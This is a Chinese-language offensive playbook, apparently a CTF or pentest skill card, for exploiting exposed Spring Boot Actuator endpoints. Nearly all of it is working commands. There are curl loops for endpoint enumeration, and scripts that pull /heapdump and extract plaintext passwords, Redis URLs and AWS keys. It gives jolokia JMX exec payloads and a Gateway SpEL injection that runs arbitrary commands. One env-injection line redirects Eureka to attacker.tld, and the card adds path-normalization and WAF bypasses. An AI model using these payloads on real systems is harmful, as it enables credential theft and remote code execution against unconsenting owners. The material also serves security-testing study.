---
title: Spring Boot Actuator 信息泄露与 RCE 利用
categories: ["web"]
topics: ["actuator 端点枚举", "heapdump 凭据提取", "jolokia JMX 注入", "gateway SpEL 注入"]
signals: ["actuator", "heapdump", "jolokia", "Whitelabel Error Page", "gateway/routes"]
load_when: 命中 /actuator 或 Whitelabel Error Page 等 Spring Boot 特征，需要从信息泄露升级到凭据复用或 RCE 时加载。
---

# Spring Boot Actuator 信息泄露与 RCE 利用

> **适用版本**：Spring Boot 1.x / 2.x / 3.x；2.0 起默认仅 HTTP 暴露 `health`、`info`，1.x 默认暴露更多，最终以 `management.endpoints.web.exposure.include` 为准（需实测）。
> **最后更新**：2026-12-05
> **覆盖**：端点枚举与暴露矩阵、`/env` 与 `/refresh` 配置注入、`/heapdump` 凭据提取、jolokia JMX RCE、Spring Cloud Gateway SpEL 注入、路径变体与 WAF 绕过。
> **参考**：Spring Boot 官方 Actuator 文档、Spring Cloud Gateway Actuator API 文档、Jolokia 参考手册；不写具体 CVE 编号，涉及漏洞以 NVD 与官方公告核对。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号（任一命中即按本卡推进）：任意不存在路径返回 `Whitelabel Error Page` HTML 白页；404 返回结构化 JSON `{"timestamp":...,"status":404,"error":"Not Found","path":"/xxx"}`；响应头含 `X-Application-Context: application:8080`（Boot 1.5.x 特征）；静态资源出现 `/webjars/**`、`/swagger-ui.html`、`/v3/api-docs`。

5 分钟命令清单：

```bash
T=http://target:8080
# 1) 基础端点：体积为 0 与 404 含义完全不同
for p in /actuator /actuator/health /actuator/info /health /info /error; do
  printf '%-24s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "$T$p")"
done
# 2) 高价值端点是否匿名可读
for p in /actuator/env /actuator/mappings /actuator/beans /actuator/configprops \
         /actuator/heapdump /actuator/loggers /actuator/jolokia/list /actuator/gateway/routes; do
  printf '%-30s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "$T$p")"
done
# 3) 版本/依赖指纹 + management 前缀变体兜底
curl -s "$T/actuator/info" | head -c 1500; echo
for p in /manage /management /admin /monitor; do
  printf '%-14s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' "$T$p")"
done
```

| 现象 | 推断 |
| --- | --- |
| `/actuator` 返回 `{"_links":{...}}` 且含 `env`、`heapdump` | 端点全量暴露，直接进凭据收割 |
| `/actuator/health` 200 而 `/actuator/env` 404 | 仅白名单暴露，试 base-path 变体与 `/actuator/health/**` 子路径 |
| 全部 401/403 且带 `WWW-Authenticate: Basic` | 启用了 Spring Security，转默认口令与白名单绕过 |
| `/actuator/env` 200 但只有少量 key | 端点开启但配置被脱敏，价值转移到 `heapdump`、`logfile` |
| `/actuator/mappings` 200 且体积很大 | 可枚举全部路由，找未授权业务接口，通常比 actuator 本身更值钱 |
| `/actuator/gateway/routes` 存在 | Spring Cloud Gateway 在跑，重点验证 SpEL 注入 |
| `/actuator/jolokia/list` 200 | classpath 含 jolokia-core，直接找可 exec 的 MBean |

## 核心知识点

### 1. 端点暴露矩阵与版本差异

同一逻辑端点在 1.x 与 2.x/3.x 下路径不同，`management.context-path`（1.x）与 `management.endpoints.web.base-path`（2.x+）又会整体改写前缀，两侧都要试：

| 端点 | 1.x 路径 | 2.x/3.x 路径 | 价值 |
| --- | --- | --- | --- |
| 索引 | 无 | `/actuator` | 列出全部可用端点 |
| 环境 | `/env` | `/actuator/env` | 数据库口令、AK/SK、内网地址 |
| 堆转储 | `/heapdump` | `/actuator/heapdump` | 内存中的明文凭据 |
| 路由 | `/mappings` | `/actuator/mappings` | 隐藏接口与参数枚举 |
| Bean/配置 | `/beans`、`/configprops` | `/actuator/beans`、`/actuator/configprops` | 数据源实现、第三方 SDK 配置 |
| 日志 | `/logfile` | `/actuator/logfile` | 路径、SQL、token 泄露 |
| JMX | 独立部署 jolokia | `/actuator/jolokia` | 反射调用任意 MBean |
| 刷新/停机 | `/refresh`、`/shutdown` | `/actuator/refresh`、`/actuator/shutdown` | 配置重载、POST 停机 |
| 会话/指标 | 无 | `/actuator/sessions`、`/actuator/prometheus` | 会话劫持、内网主机名 |

注意：2.6+ 把 `/actuator/env` 的 GET 与 POST 权限拆开（`management.endpoint.env.post.enabled`），GET 200 不代表能写。

### 2. `/env` 与 `/refresh`：配置改写到反序列化

2.x 允许 `POST /actuator/env` 写入高优先级配置层：

```bash
# 校验点：返回 200 且 body 回显 name/value 才算生效
curl -s -X POST "$T/actuator/env" -H 'Content-Type: application/json' \
  -d '{"name":"eureka.client.serviceUrl.defaultZone","value":"http://attacker.tld:8888/x"}'
curl -s -X POST "$T/actuator/refresh"     # 触发 Spring Cloud 重新解析
curl -s -X DELETE "$T/actuator/env"       # 清空覆盖层便于反复试
```

- 改写 `eureka.client.serviceUrl.defaultZone` 后 `refresh` 会让客户端向攻击者地址拉取，历史利用点是其中的 XStream 反序列化，前提是 classpath 含 eureka client 且版本落在受影响区间（需实测，按公告核对）。
- 更通用的打法：改 `logging.level` 或日志配置，让日志组件处理可控输入（log4j2 JNDI 一类），把「只读泄露」变成「可控输入源」。
- `POST /actuator/env/{name}` 用路径传 key，适合值里带 `/`、`:` 被表单解析吃掉的情况。

### 3. `/heapdump`：下载堆转储捞明文凭据

单个端点信息量最大：数据库口令、Redis 口令、云 AK/SK、JWT 密钥、其他用户会话里的明文凭据。

```bash
curl -s "$T/actuator/heapdump" -o heap.bin
file heap.bin                      # 可能是 gzip 压缩的 HPROF，也可能直接是 HPROF
gunzip -c heap.bin > heap.hprof    # 首字节 1f 8b 时解压
strings -n 6 heap.hprof | grep -Ei 'jdbc:|redis://|password|secret|access-?key' | sort -u | head -60
```

- 结构化提取用专用工具（JDumpSpider 一类）按 Spring 类名（`DataSource`、`RedisConnectionFactory`、`*Properties`）定位字段，噪声远小于 `strings`。
- 堆可达数百 MB：先 `curl -I` 看 `Content-Length`，确认磁盘与超时，必要时分段 Range 拉取。
- 拿到口令先在应用侧验证（登录页、`redis-cli ping`），确认可用再横向，避免把失效口令写进结论。

### 4. jolokia：JMX over HTTP 的通用 RCE 原语

classpath 含 `jolokia-core` 时暴露 `/actuator/jolokia`，把任意 MBean 操作映射成 HTTP：

```bash
curl -s "$T/actuator/jolokia/list" | head -c 3000     # 找 DiagnosticCommand / MLet / logging
curl -s "$T/actuator/jolokia/version"
# 形态一：加载本地已落地的 agent
curl -s -X POST "$T/actuator/jolokia" -H 'Content-Type: application/json' -d '{
  "type":"exec","mbean":"com.sun.management:type=DiagnosticCommand",
  "operation":"jvmtiAgentLoad","arguments":["/tmp/agent.jar"]}'
# 形态二：读系统属性与线程栈（只读也能拿落地目录）
curl -s "$T/actuator/jolokia/read/java.lang:type=Runtime/SystemProperties"
```

- 老版本用 `GET /actuator/jolokia/exec/<mbean>/<op>/<args>`，路径需 URL 编码，`!`、`:` 常被 WAF 拦。
- 只能读不能 exec 时，`read` 系统属性/线程栈仍能确定工作目录、classpath、临时目录，为后续写文件铺路。

### 5. Spring Cloud Gateway Actuator SpEL 注入

`/actuator/gateway` 开启时允许增删路由，filter 参数会被当 SpEL 求值，无需凭据即可 RCE（2022 年公开的 Gateway Actuator 注入类问题）：

```bash
# 1) 新增带 SpEL 的路由；命令做 Base64 规避引号与特殊字符
curl -s -X POST "$T/actuator/gateway/routes/hacktest" -H 'Content-Type: application/json' -d '{
  "predicates":[{"name":"Path","args":{"_genkey_0":"/hacktest"}}],
  "filters":[{"name":"AddResponseHeader","args":{"name":"Result",
     "value":"#{new String(T(java.util.Base64.getDecoder()).decode(\"BASE64_CMD\"))}"}}],
  "uri":"http://example.com"}'
curl -s -X POST "$T/actuator/gateway/refresh"           # 2) 刷新即触发求值
curl -s "$T/actuator/gateway/routes/hacktest"           # 3) 读回结果
curl -s -X DELETE "$T/actuator/gateway/routes/hacktest" # 4) 清理
```

变体：`RewritePath` 的 `replacement`、`SetStatus` 的 `status` 同样承载表达式；「写路由」与「`refresh`」必须两步都成功。

## 攻击链与解题流程

### Step 1 指纹与端点可用性确认

- **目的**：确认 Spring Boot、确认哪些端点匿名可读、拿版本依赖线索。
- **命令**：`curl -s -i "$T/actuator" | head -40`、`curl -s "$T/actuator/env" | head -c 4000`、`curl -s "$T/actuator/mappings" | head -c 4000`。
- **前提**：目标可直连，或反代未按精确路径拦截。
- **失败分支**：全 404 → 试 `/manage`、`/management` 与独立 management 端口（8081/9090）；全 401 → 转 Step 2 的凭据路线。

### Step 2 情报收割：env / mappings / configprops

- **目的**：不触发敏感操作前，先拿内网地址、数据库、第三方凭据与隐藏接口。
- **命令**：

```bash
curl -s "$T/actuator/env" | jq -r '..|objects|select(has("property"))|.property.source+" "+.property.value' | head -50
curl -s "$T/actuator/mappings" | grep -oE '"pattern":"[^"]+"' | sort -u
```

- **前提**：`env` 或 `mappings` 至少一个可读。
- **失败分支**：只有 `health` → 读其 `components`（db、redis、diskSpace）推断拓扑，再回 Step 3。

### Step 3 凭据获取：heapdump 与 logfile

- **目的**：把「配置可见」变成「口令可登录」。
- **命令**：`curl -s "$T/actuator/heapdump" -o heap.bin`（流程见核心知识点 3）；`curl -s "$T/actuator/logfile" | tail -100`。
- **前提**：端点可读；磁盘能容纳堆体。
- **失败分支**：413/超时 → Range 分段或改走 `logfile`；logfile 不可读 → 用 `/actuator/loggers` 提级 TRACE 后等敏感输入被打印。

### Step 4 升级到代码执行

- **目的**：在三条原语中选最小可行路径。
- **命令**：

```bash
curl -s -X POST "$T/actuator/gateway/routes/x" -H 'Content-Type: application/json' -d @route.json  # A: SpEL
curl -s -X POST "$T/actuator/jolokia" -H 'Content-Type: application/json' -d @exec.json            # B: JMX
curl -s -X POST "$T/actuator/env" -H 'Content-Type: application/json' -d @env.json                 # C: 配置注入
```

- **前提**：对应端点存在且允许写；SpEL 需 Gateway 依赖，jolokia 需出网或已落地文件。
- **失败分支**：SpEL 400 → JSON 结构错（`_genkey_0`、`args` 名、filter 顺序）；jolokia `InstanceNotFoundException` → MBean 名错，回 `/list` 查；`/refresh` 404 → 无 spring-cloud-context。

### Step 5 结果落地与清理

- **目的**：验证执行结果并清掉临时路由/配置。
- **命令**：`curl -s "$T/actuator/gateway/routes/hacktest"`、`curl -s -X DELETE "$T/actuator/gateway/routes/hacktest"` 后 `refresh`、`curl -s -X DELETE "$T/actuator/env"`。
- **前提**：Step 4 产生可观测副作用。
- **失败分支**：无回显 → 改外带（DNS/HTTP 监听）；执行成功但无 flag → 回 `mappings` 找业务接口，flag 常在业务侧。

## 常见变体与绕过

- **前缀与端口改写**：`management.context-path=/manage`、`management.endpoints.web.base-path=/monitor`、`management.server.port=8081`，先试这三种再判定不存在。
- **路径规范化绕过**：`/actuator/;/env`、`/actuator/env/`、`/actuator//env`、`/actuator/./env`、`/actuator/%2e/env`、`/actuator/env%00`、`/actuator/env.json`、`/actuator/env/xxx`；Tomcat/Undertow/Jetty 规范化行为不同，逐个试。
- **Security 白名单**：`/actuator/health/**`、`/actuator/info` 常 `permitAll`，健康分组 `/actuator/health/db` 可能带出组件细节。
- **Shiro/自研拦截器**：常只匹配精确路径 `/actuator/env`，加尾斜杠或 `;` 参数即可穿透，dispatcher 仍解析到同一 handler。
- **反代精确拦截**：`location = /actuator/env { deny all; }` 对 `/actuator/env/` 无效；注意 `X-Forwarded-Prefix` 会改变路由匹配。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/依赖 | 用途 |
| --- | --- | --- |
| curl | 7.6x+ | 端点探测、POST 改写、下载 heapdump |
| jq | 1.6+ | 解析 `_links`、env、mappings |
| binutils（`strings`） | 任意 | heapdump 字符串粗筛 |
| JDumpSpider | JDK 8+ | heapdump 结构化提取 Spring 凭据 |
| Eclipse MAT | 1.13+ | OQL 精确查询大堆 |
| nuclei | 2.9+ | actuator 系列模板化检测 |

### 模板 1：端点全枚举（含前缀变体）

```bash
T=${1:-http://target:8080}
for b in /actuator /manage /management /monitor; do
  for e in "" env heapdump mappings beans configprops logfile loggers jolokia/list gateway/routes; do
    u="$T$b/$e"; u="${u%\/}"
    r=$(curl -s -m 5 -o /dev/null -w '%{http_code} %{size_download}' "$u")
    case "$r" in 200*|401*|403*|405*) printf '%-58s %s\n' "$u" "$r";; esac
  done
done
```

### 模板 2：heapdump 取凭据

```bash
T=$1; curl -s "$T/actuator/heapdump" -o /tmp/h.bin || exit 1
[ "$(head -c2 /tmp/h.bin | xxd -p)" = "1f8b" ] && gunzip -c /tmp/h.bin > /tmp/h.hprof || cp /tmp/h.bin /tmp/h.hprof
strings -n 6 /tmp/h.hprof | grep -Eio '(jdbc:[a-z0-9]+://[^ "]+|redis://[^ "]+|AKIA[0-9A-Z]{16}|password[=:][^ ]{1,40})' | sort -u | head -60
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| heapdump 不是原始 HPROF | `file` 显示 gzip，MAT 打不开 | `xxd -l 4` 看是否 `1f8b`，是则 gunzip 后再分析 |
| 把 200 当端点可用 | 返回白页 HTML | 看 `size_download` 与 `Content-Type`，JSON 端点应为 `application/json` |
| GET 可读误判为可写 | POST 返回 405 | 看 `Allow` 头与 `management.endpoint.env.post.enabled` |
| SpEL 400 反复重试 | 始终 `{"status":400}` | 先用无 filter 的最小 route.json 验证结构再加表达式 |
| jolokia 404 就放弃 | 目标确有 JMX | 试 `/jolokia/list`、`/actuator/jolokia/list`、`/jolokia/version` |
| `/refresh` 空 body 当失败 | 实际成功 | 无配置变更时返回 `[]`，以状态码与日志为准 |
| 堆里口令直接横向 | 目标已轮换/加密 | 先在应用侧验证登录，再判断是否可利用 |

## 进阶方向

- `/actuator/mappings` → 未授权业务接口，绕过 actuator 本身的权限收缩。
- Spring Boot Admin（`/instances`、`/applications`）聚合多实例，一个面板泄露整片内网。
- Spring Cloud Config Server 的 `/env`、`/{app}/{profile}` 常含 `encrypt.key`，可解出全部密文。
- 自定义 `@Endpoint` 常直接调用业务方法，`mappings` 里的非标准前缀往往比官方端点更危险。

## 参考来源

1. Spring Boot Actuator 参考文档 — https://docs.spring.io/spring-boot/reference/actuator/index.html（访问于 2026-12-05）
2. Actuator Endpoints 列表 — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-05）
3. Spring Boot 2.7 Actuator 文档（默认暴露差异） — https://docs.spring.io/spring-boot/docs/2.7.x/reference/html/actuator.html（访问于 2026-12-05）
4. Spring Cloud Gateway Actuator API — https://docs.spring.io/spring-cloud-gateway/reference/spring-cloud-gateway/actuator-api.html（访问于 2026-12-05）
5. Jolokia 参考手册 — https://jolokia.org/reference/html/index.html（访问于 2026-12-05）
6. Spring 官方安全公告 — https://spring.io/security（访问于 2026-12-05）
7. NVD 漏洞检索（核对 CVE） — https://nvd.nist.gov/vuln/search（访问于 2026-12-05）
8. PayloadsAllTheThings（Actuator 段） — https://github.com/swisskyrepo/PayloadsAllTheThings（访问于 2026-12-05）
